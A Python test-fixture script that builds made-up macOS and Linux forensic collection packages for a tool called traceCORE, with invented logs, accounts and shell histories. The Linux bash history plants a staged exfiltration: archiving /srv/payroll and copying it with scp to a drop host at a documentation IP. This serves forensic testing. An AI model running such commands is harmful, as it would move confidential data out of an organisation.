# Builds two made-up exchange packages as a macOS and a Linux collector would (Phases D and E stand-ins), with
# traceCORE's own package writer. Every value is invented: documentation IPs (192.0.2.0/24, 198.51.100.0/24,
# 203.0.113.0/24), northwind.example names.
# Usage: python3 make_packages.py <app folder> <out folder>   -> <out>/mac-pkg, <out>/linux-pkg, <out>/linux-pkg.zip
import json, os, sys
app, out = sys.argv[1], sys.argv[2]
sys.path.insert(0, os.path.join(app, 'exchange'))
import tcx

def tree(root, files):
    for rel, text in files.items():
        p = os.path.join(root, *rel.split('/')); os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, 'w', encoding='utf-8', newline='\n') as f:
            f.write(text)

mac = os.path.join(out, 'src-mac'); lin = os.path.join(out, 'src-linux')
tree(mac, {
  'var/log/install.log': '2026-11-02 16:05:11-05 Northwind-MBP installd[412]: PackageKit: Installed "RemoteHelper" (1.4.2)\n',
  'Users/sam/Library/Preferences/com.apple.loginwindow.plist': '<?xml version="1.0" encoding="UTF-8"?>\n<plist version="1.0"><dict><key>lastUserName</key><string>sam</string></dict></plist>\n',
  'unified-log/logins.ndjson': '{"timestamp":"2026-11-02 21:14:02.511-0000","process":"loginwindow","eventMessage":"Login Window Application Started"}\n{"timestamp":"2026-11-02 21:20:40.100-0000","process":"sshd","eventMessage":"Accepted keyboard-interactive for sam from 203.0.113.45 port 51122"}\n',
  'Users/sam/.zsh_history': ': 1793652101:0;curl -o /tmp/rh.pkg https://downloads.northwind.example/rh.pkg\n',
})
tree(lin, {
  'var/log/auth.log': 'Nov  2 16:20:40 nw-files sshd[2211]: Accepted password for svc-backup from 198.51.100.23 port 40122 ssh2\nNov  2 16:21:05 nw-files sudo: svc-backup : TTY=pts/0 ; PWD=/home/svc-backup ; USER=root ; COMMAND=/usr/bin/tar czf /tmp/payroll.tgz /srv/payroll\n',
  'etc/passwd': 'root:x:0:0:root:/root:/bin/bash\nsvc-backup:x:1001:1001:Backup service:/home/svc-backup:/bin/bash\n',
  'home/svc-backup/.bash_history': 'tar czf /tmp/payroll.tgz /srv/payroll\nscp /tmp/payroll.tgz drop@192.0.2.200:/in/\n',
  'journal/sshd.json': '{"__REALTIME_TIMESTAMP":"1793654440000000","_COMM":"sshd","MESSAGE":"Accepted password for svc-backup from 198.51.100.23 port 40122 ssh2"}\n',
})
base = {'Producer': {'Tool': 'traceCORE fixture collector', 'Version': '7.5.0-dev', 'Note': 'Made-up package for tests; stands in for the Phase D/E collectors.'},
        'Case': {'CaseId': 'Northwind-Shelters/Wire-fraud/WORKSTATION-01', 'EvidenceId': '', 'Authority': 'Signed engagement letter (made up)'},
        'Definitions': {'Version': '2026.11.29'}, 'Custody': [{'Action': 'Collection started', 'Item': 'fixture'}, {'Action': 'Collection finished', 'Item': 'fixture'}]}
m = dict(base, Acquisition={'Os': 'macos', 'Computer': 'NW-EXAMINER-MAC', 'Examiner': 'tech1 (made up)', 'StartUtc': '2026-11-25 19:00:00 UTC', 'EndUtc': '2026-11-25 19:04:10 UTC', 'Method': 'live collection, read-only', 'Scope': 'system and user logs for sam', 'TargetChanges': 'none', 'Errors': ['Unified log: 2 of 3 predicates returned no data (logging off for those)']},
        Source={'Os': 'macos', 'OsVersion': '15.1', 'Device': 'Northwind-MBP', 'Volume': 'Macintosh HD - Data', 'Account': 'sam'},
        Coverage=[{'Definition': 'TC-MAC-FA-0046', 'Status': 'denied', 'Why': 'Full Disk Access not granted'}, {'Definition': 'TC-MAC-FA-0007', 'Status': 'absent', 'Why': 'no Office installed'}],
        Files=[{'From': 'var/log/install.log', 'Original': '/var/log/install.log', 'Definition': ''},
               {'From': 'Users/sam/Library/Preferences/com.apple.loginwindow.plist', 'Original': '/Library/Preferences/com.apple.loginwindow.plist'},
               {'From': 'unified-log/logins.ndjson', 'Original': 'log show --predicate (export)', 'Coverage': 'partial'},
               {'From': 'Users/sam/.zsh_history', 'Original': '/Users/sam/.zsh_history'}])
l = dict(base, Acquisition={'Os': 'linux', 'Computer': 'NW-EXAMINER-LNX', 'Examiner': 'tech1 (made up)', 'StartUtc': '2026-11-25 20:00:00 UTC', 'EndUtc': '2026-11-25 20:02:30 UTC', 'Method': 'live collection, read-only', 'Scope': 'auth logs, accounts, shell history', 'TargetChanges': 'none', 'Errors': []},
        Source={'Os': 'linux', 'OsVersion': 'Ubuntu 24.04 LTS', 'Device': 'nw-files', 'Volume': '/', 'Account': 'svc-backup'},
        Coverage=[{'Definition': 'TC-LNX-FA-0009', 'Status': 'skipped by scope', 'Why': 'not in the authorised scope'}],
        Files=[{'From': 'var/log/auth.log', 'Original': '/var/log/auth.log'}, {'From': 'etc/passwd', 'Original': '/etc/passwd'},
               {'From': 'home/svc-backup/.bash_history', 'Original': '/home/svc-backup/.bash_history'}, {'From': 'journal/sshd.json', 'Original': 'journalctl -o json _COMM=sshd (export)'}])
print(json.dumps(tcx.write(mac, m, os.path.join(out, 'mac-pkg'))))
print(json.dumps(tcx.write(lin, l, os.path.join(out, 'linux-pkg'), os.path.join(out, 'linux-pkg.zip'))))
